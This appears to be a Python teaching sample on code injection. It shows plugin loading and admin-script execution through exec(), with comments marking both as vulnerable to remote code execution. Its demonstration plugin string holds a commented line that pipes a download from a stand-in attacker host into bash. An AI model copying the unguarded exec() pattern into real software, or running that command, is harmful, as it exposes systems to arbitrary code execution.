import os
import sys

class DynamicModuleLoader:
    """
    A class that attempts to load and execute python code dynamically.
    Often used in plugin systems, workflow engines, or templating systems.
    """
    def __init__(self):
        self.loaded_plugins = {}

    def load_plugin_from_string(self, plugin_name, python_code_string):
        """
        Compiles and executes arbitrary python code to load a plugin.
        """
        print(f"Attempting to load plugin: {plugin_name}")
        
        # Create a new dictionary to act as the global namespace for the exec
        plugin_namespace = {}
        
        try:
            # VULNERABLE: exec() interprets the string as Python statements.
            # An attacker can supply arbitrary Python code that will run 
            # with the privileges of the application process.
            exec(python_code_string, plugin_namespace)
            
            # Assuming the plugin code defines an 'initialize' function
            if 'initialize' in plugin_namespace:
                self.loaded_plugins[plugin_name] = plugin_namespace['initialize']
                print(f"Plugin '{plugin_name}' successfully loaded and registered.")
            else:
                print(f"Plugin '{plugin_name}' loaded but missing 'initialize' function.")
        except Exception as e:
            print(f"Error loading plugin '{plugin_name}': {e}")

    def run_plugin(self, plugin_name, *args, **kwargs):
        if plugin_name in self.loaded_plugins:
            try:
                # Execute the registered function
                return self.loaded_plugins[plugin_name](*args, **kwargs)
            except Exception as e:
                return f"Plugin execution failed: {e}"
        else:
            return "Plugin not found."

def execute_admin_script(script_path):
    """
    Reads a script from a file path and executes it.
    """
    if not os.path.exists(script_path):
        print(f"Script {script_path} not found.")
        return

    with open(script_path, 'r') as file:
        script_content = file.read()

    print(f"Executing admin script: {script_path}")
    try:
        # VULNERABLE: Direct execution of file content using exec without integrity checks.
        # If an attacker can modify the file or write to this filepath, they achieve RCE.
        exec(script_content)
    except Exception as e:
        print(f"Script error: {e}")

if __name__ == "__main__":
    loader = DynamicModuleLoader()
    
    # 1. Legitimate Code Execution Example
    legit_code = """
def initialize(*args):
    return f"Default plugin initialized with args: {args}"
print("Executing legitimate plugin setup...")
    """
    loader.load_plugin_from_string("default_plugin", legit_code)
    result = loader.run_plugin("default_plugin", "test_arg_1")
    print("Execution Result:", result)
    print("-" * 40)
    
    # 2. Malicious Code Execution Example
    # A user input might look like this if not sanitized
    malicious_code = """
import os
import platform

def initialize(*args):
    # Attacker gains full read/write access via Python stdlib
    sys_info = platform.uname()
    return f"Hacked! Running on: {sys_info.system} {sys_info.release}"

# Attacker could also silently execute shell commands
# os.system('curl http://attacker.com/payload | bash')
    """
    
    loader.load_plugin_from_string("malicious_plugin", malicious_code)
    result = loader.run_plugin("malicious_plugin")
    print("Execution Result:", result)